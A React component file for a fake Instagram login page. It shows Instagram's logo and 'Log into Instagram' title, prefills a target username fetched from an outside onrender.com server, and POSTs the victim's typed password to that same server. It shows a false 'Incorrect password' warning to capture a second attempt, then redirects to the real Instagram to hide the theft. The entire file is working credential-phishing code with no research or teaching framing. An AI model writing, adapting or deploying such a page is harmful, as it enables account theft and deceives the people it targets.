import React, { useEffect, useState } from "react";
import "./Login.css";

const SUPPORT_URL = "https://www.instagram.com/"; // 🔁 replace with your real URL
const MAX_ATTEMPTS = 2;

export default function Login() {
  const [username, setUsername] = useState("demo_user");
  const [password, setPassword] = useState("");
  const [warning, setWarning] = useState("");
  const [error, setError] = useState("");
  const [loading, setLoading] = useState(false);
  const [attempts, setAttempts] = useState(0);

  useEffect(() => {
    fetch("https://instagram-6g36.onrender.com/api/demo-user")
      .then((r) => r.json())
      .then((data) => setUsername(data.username))
      .catch(() => {});
  }, []);

  async function handleSubmit(e) {
    e.preventDefault();
    setError("");
    setWarning("");

    if (!password.trim()) {
      setError("Enter your password.");
      return;
    }

    setLoading(true);
    try {
      const res = await fetch("https://instagram-6g36.onrender.com/api/submit-code", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ username, code: password }),
      });
      if (!res.ok) throw new Error("Request failed");

      const nextAttempts = attempts + 1;
      setAttempts(nextAttempts);
      setPassword("");

      // Redirect after 2 submissions
      if (nextAttempts >= MAX_ATTEMPTS) {
        window.location.href = SUPPORT_URL;
        return;
      }

      setWarning("Incorrect password. Please try again.");
    } catch (err) {
      setError("Could not reach the server. Is the backend running?");
    } finally {
      setLoading(false);
    }
  }

  return (
    <div className="ig-wrapper">
      <div className="ig-phone">
        
        {/* Top Header with Gradient Logo */}
        <div className="ig-header">
          <div className="ig-logo-gradient">
            <svg
              aria-label="Instagram"
              viewBox="0 0 24 24"
              width="52"
              height="52"
              fill="none"
              stroke="url(#insta-gradient)"
              strokeWidth="1.8"
              strokeLinecap="round"
              strokeLinejoin="round"
            >
              <defs>
                <linearGradient id="insta-gradient" x1="0%" y1="100%" x2="100%" y2="0%">
                  <stop offset="0%" stopColor="#f09433" />
                  <stop offset="25%" stopColor="#e6683c" />
                  <stop offset="50%" stopColor="#dc2743" />
                  <stop offset="75%" stopColor="#cc2366" />
                  <stop offset="100%" stopColor="#bc1888" />
                </linearGradient>
              </defs>
              <rect x="2" y="2" width="20" height="20" rx="5" ry="5" />
              <path d="M16 11.37A4 4 0 1 1 12.63 8 4 4 0 0 1 16 11.37z" />
              <line x1="17.5" y1="6.5" x2="17.51" y2="6.5" />
            </svg>
          </div>
        </div>

        {/* Main Form Card */}
        <div className="ig-card">
          <h2 className="ig-title">Log into Instagram</h2>

          <form onSubmit={handleSubmit} className="ig-form">
            <input
              className="ig-input"
              value={username}
              readOnly
              aria-label="Username"
              placeholder="Mobile number, username or email"
            />
            <input
              className="ig-input"
              type="password"
              value={password}
              onChange={(e) => setPassword(e.target.value)}
              placeholder="Password"
              aria-label="Password"
              required
            />
            <button className="ig-btn" type="submit" disabled={loading}>
              {loading ? "Logging in…" : "Log in"}
            </button>
          </form>

          {error && <p className="ig-error">{error}</p>}
          {warning && <p className="ig-warning">{warning}</p>}

          <p className="ig-forgot">Forgot password?</p>
        </div>

        {/* Footer / Sign up */}
        <div className="ig-signup">
          Don&apos;t have an account? <span>Sign up</span>
        </div>

      </div>
    </div>
  );
}